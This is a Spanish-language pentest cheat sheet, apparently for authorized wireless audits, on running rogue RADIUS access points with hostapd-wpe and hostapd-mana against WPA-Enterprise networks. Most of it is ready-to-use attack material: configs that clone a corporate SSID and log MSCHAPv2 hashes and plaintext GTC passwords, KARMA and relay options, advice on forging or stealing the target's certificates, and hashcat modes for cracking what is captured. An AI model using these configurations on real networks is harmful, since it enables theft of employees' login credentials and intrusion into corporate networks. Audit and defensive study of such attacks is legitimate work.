# hostapd-wpe / hostapd-mana — Rogue RADIUS para WPA-Enterprise

## hostapd-wpe vs hostapd-mana — Cuando Usar Cada Uno

```
hostapd-wpe:
  + Captura MSCHAPv2 hashes (PEAP/TTLS con MSCHAPv2 inner)
  + Soporta EAP-MD5
  - NO soporta EAP-GTC dentro de PEAP (inner EAP negotiation falla)
  - NO soporta relay (sycophant)
  → Usar para: PEAP-MSCHAPv2, TTLS-MSCHAPv2, EAP-MD5

hostapd-mana (fork de hostapd con extensiones MANA):
  + Todo lo de hostapd-wpe (con mana_wpe=1)
  + Soporta EAP-GTC dentro de PEAP (captura credenciales en texto plano)
  + Soporta relay via wpa_sycophant (con enable_sycophant=1)
  + KARMA/MANA para asociacion automatica
  → Usar para: EAP-GTC/PEAP, relay attacks, captura de cualquier metodo EAP
```

## hostapd-wpe — Config Basica

```bash
cat > /etc/hostapd-wpe/hostapd-wpe.conf << 'CONF'
interface=wlan0
ssid=[SSID_CORPORATIVO_EXACTO]
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd.eap_user
ca_cert=/etc/hostapd-wpe/certs/ca.pem
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
CONF

hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
```

## hostapd-mana — Config para EAP-GTC (Captura Plaintext)

```bash
# EAP user file: GTC en inner phase (phase 2)
cat > /tmp/mana-users << 'EOF'
* PEAP,TTLS,TLS
"t" GTC,MSCHAPV2,TTLS-PAP,TTLS-CHAP,TTLS-MSCHAP,MD5,TTLS-MSCHAPV2 "t" [2]
EOF

cat > /tmp/mana-gtc.conf << 'CONF'
interface=wlan1
driver=nl80211
ssid=[SSID_CORPORATIVO_EXACTO]
channel=44
hw_mode=a
enable_mana=0
mana_wpe=1
mana_credout=/tmp/mana-creds.txt
mana_eapsuccess=1
ieee8021x=1
eap_server=1
eap_user_file=/tmp/mana-users
ca_cert=/path/to/ca.crt
server_cert=/path/to/server.crt
private_key=/path/to/server.key
dh_file=/etc/hostapd-wpe/certs/dh
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
rsn_pairwise=CCMP
CONF

hostapd-mana /tmp/mana-gtc.conf
# Credenciales en /tmp/mana-creds.txt (texto plano si GTC)
```

### Opciones MANA clave

| Opcion | Efecto |
|--------|--------|
| `mana_wpe=1` | Captura credenciales WPE (MSCHAPv2 hashes, GTC plaintext) |
| `mana_eapsuccess=1` | Siempre envia EAP-Success al cliente (auth "exitosa") |
| `enable_sycophant=1` | Activa relay via wpa_sycophant (NO combinar con mana_eapsuccess) |
| `sycophant_dir=/tmp/` | Directorio para archivos de estado del relay |
| `enable_mana=1` | KARMA: responde a cualquier SSID probe |
| `mana_loud=1` | MANA loud: responde incluso sin probe |

### Certificados — Maximo Impacto

```
Para maximizar clientes que aceptan la conexion:
1. Usar certificados reales del objetivo (si se obtuvieron via acceso previo)
2. Generar certificados con el mismo CN/OU/O que el servidor RADIUS real
3. Extraer info del cert real: tshark -r captura.pcap -Y "tls.handshake.certificate"
4. Si hay acceso al CA del objetivo: firmar tu cert con ese CA
```

## Output de Credenciales

```
# hostapd-wpe: /var/log/hostapd-wpe.log
# hostapd-mana: archivo especificado en mana_credout

# Formato MSCHAPv2 (para hashcat):
# user::::NT_RESPONSE:CHALLENGE
# Crackear con hashcat -m 5500 (NetNTLMv1) o -m 5600 (NetNTLMv2)

# Formato GTC (texto plano):
# Credenciales capturadas directamente — no requiere crackeo
```

## Indicador Critico

```
Si el cliente se conecta SIN advertencia de certificado invalido:
→ No valida el servidor RADIUS → OWISAM-TR-005 CRITICO
```

## Errores Comunes

```
hostapd-wpe + EAP-GTC:
  Sintoma: "authentication failed - EAP type: 0 (unknown)"
           "Supplicant used different EAP type: 25 (PEAP)"
  Causa:   hostapd-wpe no maneja EAP-GTC dentro del tunel PEAP
  Fix:     Usar hostapd-mana con mana_wpe=1

hostapd-mana + relay + mana_eapsuccess:
  Sintoma: Relay no funciona (SYCOPHANT_STATE queda en "I")
  Causa:   mana_eapsuccess completa la auth localmente sin relay
  Fix:     NO usar mana_eapsuccess cuando se hace relay
```
